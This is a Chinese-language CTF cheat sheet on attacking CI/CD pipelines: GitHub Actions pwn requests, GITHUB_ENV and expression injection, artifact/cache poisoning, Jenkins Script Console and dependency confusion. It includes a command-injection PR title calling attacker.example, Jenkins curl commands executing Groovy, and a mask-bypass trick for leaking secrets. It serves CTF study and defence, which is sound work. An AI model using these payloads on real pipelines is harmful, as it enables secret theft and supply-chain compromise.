---
title: CTF Web - CI/CD 与软件供应链攻击
categories: ["web"]
topics:
  - GitHub Actions 触发器
  - pwn request
  - 表达式注入
  - GITHUB_ENV 注入
  - artifact 与 cache 投毒
  - Jenkins Script Console
  - OIDC 与依赖混淆
signals:
  - ".github/workflows/"
  - "pull_request_target"
  - "workflow_run"
  - "${{ github.event."
  - "Jenkins"
  - "GITHUB_TOKEN"
  - "id-token: write"
  - "scriptText"
load_when: 题目给出 workflow/Jenkinsfile/.gitlab-ci.yml、CI 日志或 runner 面板，怀疑可通过 PR 或流水线取得代码执行/secret 时加载。
---
# CI/CD 与软件供应链攻击

> **适用版本**: GitHub Actions（2024–2026 托管 runner）；Jenkins 2.4xx/LTS；GitLab CI 16–18；本文示例以 Ubuntu runner 为主
> **最后更新**: 2026-11-29
> **覆盖**: 触发器信任边界、pwn request、表达式与 GITHUB_ENV 注入、artifact/cache 投毒、Jenkins/GitLab、OIDC 与依赖混淆
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 附件或仓库内有 `.github/workflows/*.yml`、`Jenkinsfile`、`.gitlab-ci.yml`、`azure-pipelines.yml`。
- workflow 中出现 `pull_request_target`、`workflow_run`、`issue_comment`，且随后 checkout 了 PR 的 head。
- `run:` 里直接拼接 `${{ github.event.pull_request.title }}`、`${{ github.event.comment.body }}`。

### 5 分钟检查清单

```bash
# 1) 枚举 CI 配置并定位危险组合
find . -path './.github/workflows/*' -o -name Jenkinsfile -o -name '.gitlab-ci.yml' 2>/dev/null
grep -RInE 'pull_request_target|workflow_run|issue_comment|\$\{\{ *github\.event|GITHUB_ENV|persist-credentials|permissions:|secrets\.' \
  .github .gitlab-ci.yml Jenkinsfile 2>/dev/null

# 2) 看触发器与显式 checkout 的 ref（最关键的一步）
grep -RInA4 'on:' .github/workflows | head -60
grep -RIn 'ref:.*pull_request|repository:.*pull_request|head\.sha|head\.ref' .github/workflows

# 3) Jenkins 指纹与未授权面
curl -s -I http://jenkins.example:8080/ | grep -iE 'X-Jenkins|X-Instance-Identity'
curl -s -o /dev/null -w '%{http_code}\n' http://jenkins.example:8080/script
curl -s 'http://jenkins.example:8080/api/json?tree=jobs[name,url]' | head -c 500
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `pull_request_target` + `ref: ${{ github.event.pull_request.head.sha }}` | 高危 pwn request：特权上下文执行 PR 代码 |
| `workflow_run` 下载 PR 产物后执行 | 特权 job 消费不可信 artifact，可能命令执行 |
| `run: echo "${{ github.event.issue.title }}"` | 表达式注入进入 shell，标题可控即可注入命令 |

## 核心知识点

### 1. 触发器与信任边界

| 触发器 | 运行上下文 | secrets | GITHUB_TOKEN | 典型风险 |
| --- | --- | --- | --- | --- |
| `pull_request`（fork） | PR 合并提交，只读 | 无 | 只读 | 可执行 PR 代码但拿不到 secret；可投毒 artifact/cache |
| `pull_request`（同仓库分支） | 同上 | 有 | 可配置 | 有写权限协作者可读 secret |
| `pull_request_target` | base 仓库默认分支上下文 | 有 | 通常可写 | 若 checkout head 或消费 PR 内容 → pwn request |
| `workflow_run` | base 仓库默认分支，特权 | 有 | 可写 | 消费 PR artifact 时把不可信数据带进特权上下文 |
| `issue_comment` | base 仓库，特权 | 有 | 可写 | 评论正文由外部用户可控，易表达式/命令注入 |

`pull_request_target` 的设计目的是给 PR 打标签/评论；它不检出 PR 代码。危险组合是「特权触发器 + 显式检出/执行 PR 内容」。`GITHUB_TOKEN` 的默认权限随仓库设置而变（新仓库默认只读，老仓库可能 `write-all`）；`permissions:` 只约束 token，不约束 secrets。checkout 的 `persist-credentials` 默认 `true`，会把 token 写进本地 git 配置，后续任何脚本都能读。

### 2. 表达式注入与 shell 拼接

PR 标题/正文、issue 正文、评论、commit message、`head_ref` 都来自外部输入。`run:` 里插入这些值等于 shell 拼接：PR 标题设为 `"; id; curl https://attacker.example/$(id -u) #` 即可执行命令。`actions/github-script` 里拼接同样危险（JS 注入）；`if:` 是表达式求值，不经过 shell，风险不同。修复方式是用环境变量中转（`env: TITLE: ${{ github.event.pull_request.title }}` 后 `printf '%s\n' "$TITLE"`）。CodeQL 的 `actions-envvar-injection` 查询专门覆盖这类问题。

### 3. GITHUB_ENV 环境文件与 pwn request 链

runner 通过环境文件在 step 之间传递变量，多行值用 heredoc（`echo 'K<<EOF'; cat f; echo EOF >> "$GITHUB_ENV"`）。若 `f` 含一行 `EOF`，heredoc 提前结束，后续行被当作 `NAME=value` 写入环境文件。Hack.lu CTF 2025 的 KONTINUERLIG 正是此链：`git diff --name-only` 输出进入 `GITHUB_ENV`，攻击者在 PR 中提交名为 `EOF` 的文件和名为 `LD_PRELOAD=.../libinject.so` 的文件；后者成为环境变量，后续 action 启动时加载该 so，其 constructor 运行 `hijack.py` 并覆写 `INPUT_PATH` 指向伪 `json.py`，污染 `upload-artifact` 产物。特权 job 下载后执行 `github-script`，伪入口用 `GH_TOKEN` 创建 `flag`/`reviewed` 标签放行后续 workflow。

同一题另有两条辅助链：`prerelease.yml` 的 `docker build ./docker/` 被 PR 用符号链接指向仓库根，Dockerfile 在构建期改写 `main`；`flag.yml` 先打印 commit subject，runner 在打码前解析 `::add-matcher::test.json`，matcher 正则 `^flag{(.*)}$` 把 secret 以注解形式泄露。**迁移到别的题必须先读 YAML，逐步确认每个信任边界。**

### 4. Artifact 与 cache 投毒

- artifact 是不可信数据：PR job 产出的二进制/脚本若在 `workflow_run` 特权 job 中执行，等于把 RCE 带进有 secrets 的上下文。安全用法只读取 PR 号、覆盖率文本，并在使用前做类型/范围校验。
- `download-artifact` 的 `run-id` 若取自不可信来源，会下载到错误 run 的产物；`name`/`path` 也应由 workflow 固定，不要拼接 PR 字段。
- 缓存按分支作用域：PR 创建的缓存默认只对 PR 可见；但 `pull_request_target` 在 base 分支上下文运行，写入的是 base 作用域，可影响后续正式构建。
- `actions/cache` 的 `restore-keys` 是前缀匹配，攻击者可提前写入一个前缀命中的恶意缓存（例如被篡改的 `node_modules`、编译产物），后续 job 恢复后执行。

### 5. Jenkins、GitLab 与 OIDC/依赖混淆

**Jenkins**：`/script`（Manage Jenkins → Script Console）受 `Administer` 权限控制，等价管理员，可执行 Groovy、起子进程、读写文件、解密凭据；`POST /script` 或 `/scriptText` 提交，通常需 CSRF crumb，按版本实测。CVE-2024-23897 是 CLI 的 `@file` 展开导致任意文件读取。Pipeline Groovy 受 sandbox 限制，Script Console 不受限。

**GitLab CI**：fork MR 流水线在源项目上下文运行，拿不到目标项目 protected variables，但可用共享 runner、写缓存、读有限权限的 `CI_JOB_TOKEN`；把用户可控变量拼进 `script:` 同样命令注入，`rules:` 只控制是否运行，不是权限边界。

**OIDC**：`id-token: write` 后 job 可从 `ACTIONS_ID_TOKEN_REQUEST_URL` 换 OIDC JWT，再向云 STS 换临时凭据。信任策略若只校验仓库不校验分支/环境，PR job 也能拿到云权限；`aud` 与 `sub` 是防御重点。

**依赖混淆**：内部包名未在公共源注册时，攻击者注册同名高版本；`pip --extra-index-url` 会查两个源并按版本选最高，npm 非 scope 包易被抢注，`postinstall` 在 CI 执行即代码执行。

## 攻击链与解题流程

### Step 1：拿到 workflow 与权限模型

```bash
git log --oneline -5
find .github/workflows -type f -maxdepth 1 -print
grep -RInE '^on:|permissions:|secrets:|persist-credentials|ref:' .github/workflows
```

输出里重点记三件事：触发器、job 的 `permissions`、是否 checkout PR head。失败分支：仓库只读且无 workflow 文件，转去看 Jenkins/GitLab 面板或镜像中的 CI 配置。

### Step 2：选择入口——PR 还是评论

- 有 `pull_request_target` + head checkout：直接提 PR，代码在特权上下文跑。
- 有 `issue_comment` 且命令解析评论正文：在 issue 里发触发词，正文带 payload。
- 有 `workflow_run` 且下载 artifact：先让无权限 workflow 产出恶意 artifact。
- 只有 Jenkins/GitLab：跳到 Step 5/6。

### Step 3：pwn request 的最小复现

```yaml
# 目标 workflow 的危险形态（示意）
on: pull_request_target
permissions: {contents: read, pull-requests: write}
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v5
        with: {ref: "${{ github.event.pull_request.head.sha }}"}
      - run: |
          echo "CHANGED_FILES<<EOF" >> "$GITHUB_ENV"
          git diff --name-only "${{ github.event.pull_request.base.sha }}" >> "$GITHUB_ENV"
          echo EOF >> "$GITHUB_ENV"
```

在 PR 分支提交名为 `EOF` 的文件和名为 `LD_PRELOAD=/tmp/x.so` 的文件，观察环境文件解析与后续 step 的 `env`。`permissions: contents: read` 仍可能读到只读 `github.token` 与 secrets；能写 label/comment 就足够做社工链。

失败分支：checkout 未指定 head → 文件没进 runner；heredoc 用唯一随机 delimiter → 注入失败；permissions/secrets 被移除 → 转 artifact/缓存投毒。

### Step 4：artifact 跨 job 提权

```yaml
# 无权限 job：产出恶意 artifact
- run: printf '#!/bin/sh\nid > /tmp/pwned\n' > ./pr/run.sh
- uses: actions/upload-artifact@v4
  with: {name: pr, path: pr/}

# 特权 job：下载并可能执行
- uses: actions/download-artifact@v4
  with:
    name: pr
    run-id: ${{ github.event.workflow_run.id }}
    github-token: ${{ secrets.GITHUB_TOKEN }}
- run: bash ./pr/run.sh   # 一旦执行，secret 就进入攻击者控制
```

前提是能触发 `workflow_run` 或让目标 job 下载你的 artifact。失败分支：特权 job 只读 PR 号且不执行文件 → 转 `GITHUB_ENV` 覆盖下游 action 的 `INPUT_*`，或污染缓存。

### Step 5：Jenkins Script Console

```bash
# 先确认是否已登录/有 Administer
curl -s -o /tmp/script.html -w '%{http_code}\n' http://jenkins.example:8080/script
grep -o '<title>[^<]*' /tmp/script.html

# 取 crumb 后执行 Groovy
CRUMB=$(curl -s -u 'user:token' 'http://jenkins.example:8080/crumbIssuer/api/xml?xpath=concat(//crumbRequestField,":",//crumb)')
curl -s -u 'user:token' -H "$CRUMB" --data-urlencode 'script=println new File("/flag").text' http://jenkins.example:8080/scriptText
```

常用 Groovy：`println "id".execute().text`、`println new File('/flag').text`；`Jenkins.instance.credentials` 可枚举凭据 ID，解密需相应 API。

失败分支：403 且页面是登录表单 → 需要凭据；有读权限但无 Administer → 改打 `/api/json`、`/credentials/`、job 参数注入；CSRF 报错 → 补 crumb 或改用 CLI。

### Step 6：GitLab CI 与依赖混淆

若 `.gitlab-ci.yml` 把 `$CI_COMMIT_BRANCH`、MR 标题拼进 `script:`，提 MR 即可注入；`CI_JOB_TOKEN` 只能读有限范围，fork MR 拿不到 protected variables。依赖混淆则在构建日志里找内部包名，用 `pip index versions internal-utils`、`npm view internal-utils version` 确认公共源是否已被占用。

失败分支：内部包已存在同名公共版本且锁定哈希 → 转打 `--extra-index-url` 的版本选择或 CI 变量注入。

## 常见变体与绕过

- **环境文件注入变体**：`GITHUB_OUTPUT`、`GITHUB_STATE`、`GITHUB_STEP_SUMMARY` 都按行解析；multiline 用固定随机 delimiter，别用可被输入影响的值。
- **日志打码绕过**：`::add-mask::` 会屏蔽 secret 字面量；problem matcher 在打码前注册，可用 `::add-matcher::` + 正则把 secret 变成注解。**该技巧依赖 runner 版本，需实测。**
- **依赖混淆**：内部包名抢注、`pip --extra-index-url` 版本优先、npm `postinstall`、Maven 仓库顺序、锁文件未校验。
- **Jenkins 旁路**：CVE-2024-23897 CLI 文件读取；匿名读枚举；`/script` 与 `/scriptText` 的 CSRF 差异；Agent 上执行 Groovy。

## 工具与脚本模板

### workflow 静态排查

```bash
python3 -c 'import glob,re;[print(f, sorted(set(re.findall(r"pull_request_target|workflow_run|issue_comment|github\.(?:event|head_ref)", open(f, encoding="utf-8").read())))) for f in glob.glob(".github/workflows/*.y*ml")]'
```

本地复现用 `act pull_request_target -W .github/workflows/pr.yml -e pr.json -P ubuntu-latest=catthehacker/ubuntu:act-latest`；其模拟与托管 runner 有差异，**以真实 runner 为准**

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| 看到 `pull_request_target` 就判定可打 | 必须确认后面 checkout 了 head 或消费 PR 内容；默认 checkout 是 base |
| 以为 `permissions: contents: read` 就没有 secret | secret 与 token 权限是两套；看 `secrets:` 引用与 job 上下文 |
| 在 fork PR 里找 secret | 标准 `pull_request` fork 默认无 secrets；只有 target/workflow_run 才有 |
| 忽略 checkout 的 persist-credentials | 看 `.git/config` 是否有 `http.https://github.com/.extraheader`；有则 token 已落盘 |
| OIDC 只要有 `id-token: write` 就能换云权限 | 还要信任策略允许该 repo/ref/aud，且步骤能访问 metadata 端点 |

## 进阶方向

- 自托管 runner 持久化：systemd、`~/.bashrc`、runner 缓存、Docker socket；GitHub 托管 runner 是一次性环境。
- Jenkins 利用面：CLI、agent channel、Pipeline sandbox 逃逸、插件 CVE；Script Console 只是最短路径。
- 检测与加固：CodeQL actions 查询、workflow 审计、最小权限、pin action 到 commit SHA。

## 参考来源

- [GitHub Security Lab: Preventing pwn requests](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/) — 访问于 2026-11-29
- [Hack.lu CTF 2025 KONTINUERLIG writeup](https://msanft.foo/blog/hacklu-2025-kontinuerlig/) — 访问于 2026-11-29
- [GitHub Docs: Events that trigger workflows](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows) — 访问于 2026-11-29
- [GitHub Docs: Workflow commands](https://docs.github.com/en/actions/using-workflows/workflow-commands-for-github-actions) — 访问于 2026-11-29
- [actions/runner ActionCommandManager.cs](https://github.com/actions/runner/blob/main/src/Runner.Worker/ActionCommandManager.cs) — 访问于 2026-11-29
- [Jenkins: Script Console](https://www.jenkins.io/doc/book/managing/script-console/) — 访问于 2026-11-29
- [Jenkins Security Advisory 2024-01-24](https://www.jenkins.io/security/advisory/2024-01-24/) — 访问于 2026-11-29
- [nektos/act](https://github.com/nektos/act) — 访问于 2026-11-29
- [GitLab CI/CD documentation](https://docs.gitlab.com/ee/ci/) — 访问于 2026-11-29
